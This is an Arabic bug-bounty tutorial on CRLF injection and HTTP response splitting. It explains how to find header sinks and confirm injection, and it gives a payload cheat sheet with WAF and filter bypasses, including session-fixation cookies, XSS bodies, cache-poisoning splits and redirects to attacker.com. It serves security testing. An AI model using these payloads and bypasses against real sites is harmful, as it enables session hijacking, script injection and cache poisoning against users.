# ⚡ حقن ترويسات الاستجابة (CRLF Injection & HTTP Response Splitting) — الدليل الكامل

حقن CRLF هو ثغرة "صغيرة المدخل، كبيرة الأثر": حقنان غير مرئيان (`\r\n`) يحوّلان ترويسة واحدة إلى ترويسات متعددة، أو إلى **استجابة HTTP كاملة ثانية**. المكافأة في هذه الفئة تتراوح بين مئات وآلاف الدولارات، لكن قيمتها الحقيقية تظهر عندما تُسلسِلها إلى **Session Fixation** أو **XSS** أو **تسميم كاش** — كما في تقرير حقيقي حصل على **\$8,200** مقابل "حرفين غير مرئيين".

---

## 🔍 مرحلة الـ Recon: ماذا تبحث عنه قبل الاختبار

الثغرة تحتاج **مدخلًا يصل إلى ترويسة استجابة**. لا تضيّع وقتك في اختبار كل Parameter؛ ركّز على الـ Sinks التالية:

| الـ Sink | أمثلة على المعاملات | لماذا خطير |
|---|---|---|
| **`Location:`** | `/redirect?url=`، `/login?next=`، OAuth `redirect_uri` | Open Redirect → XSS عبر Response Splitting |
| **`Set-Cookie:`** | `?lang=`، `?theme=`، `?session=` | Session Fixation / تثبيت جلسة |
| **ترويسات مخصصة** | `X-Request-Id`، `X-Trace`، `X-Edge-Trace` | Header Injection مباشر |
| **`Link:`** | canonical، `?ref=` | حقن ترويسة |
| **الـ Logs / Mail** | `User-Agent`، `Referer`، `From` في نماذج البريد | Log Forging / Email Injection |

**كيف تكتشف الـ Sink سريعًا؟** افتح صفحة إعادة توجيه أو أي Endpoint يعكس قيمتك في ترويسة، وأرسل قيمة **Canary فريدة** (بدون CRLF بعد) وتأكد أنها تظهر في الاستجابة. بعدها اختبر الحقن.

---

## ✅ التأكيد: كيف تثبت أن الثغرة حقيقية

**انعكاس القيمة في الترويسة ليس دليلًا.** يجب أن تثبت أن `\r\n` **كسرت بنية الترويسات** فعلًا.

### الخطوة 1 — Probe أساسي لترويسة جديدة

```http
GET /redirect?url=google.com%0d%0aX-Injected:%20true HTTP/1.1
Host: target.com
```

افحص **الاستجابة الخام** (Raw Response في Burp، أو `curl -i`) بحثًا عن سطر جديد:

```http
HTTP/1.1 302 Found
Location: google.com
X-Injected: true
```

إذا ظهر `X-Injected: true` كترويسة مستقلة → **الحقن مؤكد**.

### الخطوة 2 — تأكيد التحكم في الجسم (Response Splitting)

أرسل **حقنين متتاليين** (`%0d%0a%0d%0a`) لإنهاء الترويسات وبدء جسم استجابة مزيف:

```http
GET /redirect?url=%0d%0a%0d%0a<script>alert(document.domain)</script> HTTP/1.1
Host: target.com
```

إذا احتوى الـ Body على السكربت → **التحكم في الجسم مؤكد**.

### الخطوة 3 — أقوى دليل: استجابة HTTP ثانية كاملة

```http
GET /redirect?url=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a<script>alert(1)</script> HTTP/1.1
```

إذا أظهر الـ Raw Socket **استجابتين HTTP** منفصلتين → **Response Splitting حي**.

### False Positives شائعة

| السبب | لماذا ليس ثغرة |
|---|---|
| السيرفر يرمي `400 Bad Request` | CR/LF مُنقّاة — الحقن غير ممكن |
| السيرفر يشوّه `%0d%0a` إلى مسافات | Sanitization فعّال |
| الحقن يعمل في `Set-Cookie` لكن المتصفح يتجاهل Cookie جديدة | تحقق من سلوك المتصفح الفعلي |
| الحقن لا يؤثر على استجابة ثانية أو Body | مجرد انعكاس، وليس كسرًا بنيويًا |

**القاعدة:** لا تُبلغ حتى ترى **ترويسة جديدة مستقلة** أو **جسم استجابة مزيف** في الـ Raw Response.

---

## 🧪 الـ Payloads وتقنيات التجاوز

### 1. جدول الترميز (Encoding Cheat Sheet)

| الرمز | Hex | URL-encoded | ملاحظات |
|---|---|---|---|
| CR | `0x0D` | `%0D` / `%0d` | يعمل منفردًا في بعض الـ Parsers |
| LF | `0x0A` | `%0A` / `%0a` | كثير من السيرفرات تقبل LF فقط |
| CRLF | `0x0D 0x0A` | `%0D%0A` | الشكل القياسي |
| Slash-encoded | — | `%5cr%5cn` | قد يمر عبر بعض الفلاتر |
| Double URL | — | `%250d%250a` | يتجاوز فلترًا يفك الترميز مرة واحدة |
| Overlong UTF-8 | `嘊` / `嘍` | `%E5%98%8A` / `%E5%98%8D` | يُختزل إلى `\n` / `\r` في بعض Stacks |
| Unicode IIS | — | `%u000d%u000a` | خاص بـ IIS/ASP.NET |

### 2. ترويسات جاهزة للحقن

**حقن Cookie (Session Fixation):**
```text
%0d%0aSet-Cookie:PHPSESSID=attacker_session_id;Path=/
```


**حقن XSS:**
```text
%0d%0a%0d%0a<script>alert(document.cookie)</script>
```


**تعطيل الحماية ثم XSS:**
```text
%0d%0aX-XSS-Protection:0%0d%0aContent-Type:text/html%0d%0a%0d%0a<svg/onload=alert(1)>
```


**Open Redirect:**
```text
%0d%0aLocation:%20https://attacker.com
```


**تسميم الكاش (إن كانت الاستجابة مخزنة):**
```text
%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(1)</script>
```


### 3. تقنيات تجاوز الفلاتر (Bypasses)

| الفلتر | ما يمنعه | التجاوز |
|---|---|---|
| يحظر `%0D%0A` معًا | الحقن المزدوج | جرّب `%0A` منفردًا، أو `%0D` منفردًا |
| يفك الترميز مرة واحدة | `%0D%0A` | استخدم `%250D%250A` (Double Encoding) |
| يحظر `\r\n` في Java | CRLF صريح | استخدم `瘍` (U+760D، البايت المنخفض `\r`) و`瘊` (U+760A، البايت المنخفض `\n`) — **Ghost Bits Cast** |
| WAF يفك الترميز قبل التطبيق | كل ما سبق | Multi-tier decode: أرسل ترميزًا يفكّه الـ WAF بشكل مختلف عن التطبيق |
| فلتر يزيل CR/LF فقط | CRLF | جرّب `嘊`/`嘍` (Overlong UTF-8) — تُختزل لاحقًا إلى CR/LF |

> **ملاحظة تقنية:** **Ghost Bits Cast** يعمل عندما يكون الهدف خدمة Java، والفلاتر تحظر `%0D%0A` صراحةً. تُرسل الأحرف `瘍`/`瘊` التي يراها الـ WAF كأحرف Unicode آمنة، لكن الـ Backend (Angus Mail، Apache HttpClient، JDK HttpServer) يختزلها إلى CR/LF حقيقيين.

---

## 📋 جدول مرجعي سريع

| الهدف | الـ Payload | التأثير |
|---|---|---|
| ترويسة جديدة | `%0d%0aX-Injected:true` | Header Injection |
| Session Fixation | `%0d%0aSet-Cookie:admin=1` | تثبيت جلسة |
| XSS | `%0d%0a%0d%0a<script>alert(1)</script>` | تحكم في الجسم |
| Open Redirect | `%0d%0aLocation:https://evil.com` | توجيه الضحية |
| Cache Poisoning | `%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1...` | تسميم الكاش |
| Log Forgery | `User-Agent: x%0d%0a127.0.0.1 - admin ...` | تزوير السجلات |
| Bypass (Java) | `%E5%98%8D%E5%98%8A` | تجاوز WAF |
| Bypass (Double URL) | `%250d%250a` | تجاوز فلتر يفك مرة |

---

## 🧠 النموذج الذهني النهائي

| | **CRLF Injection** | **Cache Poisoning** | **Request Smuggling** |
|---|---|---|---|
| المدخل | Parameter ينعكس في **ترويسة** | Unkeyed Header | CL/TE Desync |
| التأثير المباشر | ترويسات/جسم مزيف | تسميم كاش | اختطاف طلبات |
| التأثير الأقصى | XSS / Session Fixation | XSS لجميع المستخدمين | تجاوز مصادقة |
| الشرط | CR/LF غير مُنقّاة | Cache Rule + Unkeyed | Frontend/Backend Discrepancy |

### خطواتك العملية عند كل هدف

1. **ابحث عن Sink:** أي Parameter يظهر في `Location` أو `Set-Cookie` أو ترويسة مخصصة.
2. **أثبت الانعكاس:** قيمة Canary تظهر في الترويسة.
3. **اكسر البنية:** أضف `%0d%0aX-Injected:true` — هل ظهرت ترويسة جديدة؟
4. **تحكم في الجسم:** أضف `%0d%0a%0d%0a<script>...` — هل ظهر السكربت؟
5. **أثبت Splitting:** أنشئ استجابة HTTP ثانية كاملة.
6. **سلسِل التأثير:** اربطها بـ Session Fixation أو XSS أو Cache Poisoning.
7. **إن رأيت ترويسة جديدة أو جسمًا مزيفًا في Raw Response** → **لديك تقرير قوي**.

> ⚠️ **تحذير:** لا تستخدم `Set-Cookie` لتثبيت جلسة مستخدم حقيقي، ولا تسمم كاشًا مشتركًا. أثبت التأثير على **جلستك أنت** أولًا، ثم وثّق السلسلة في التقرير.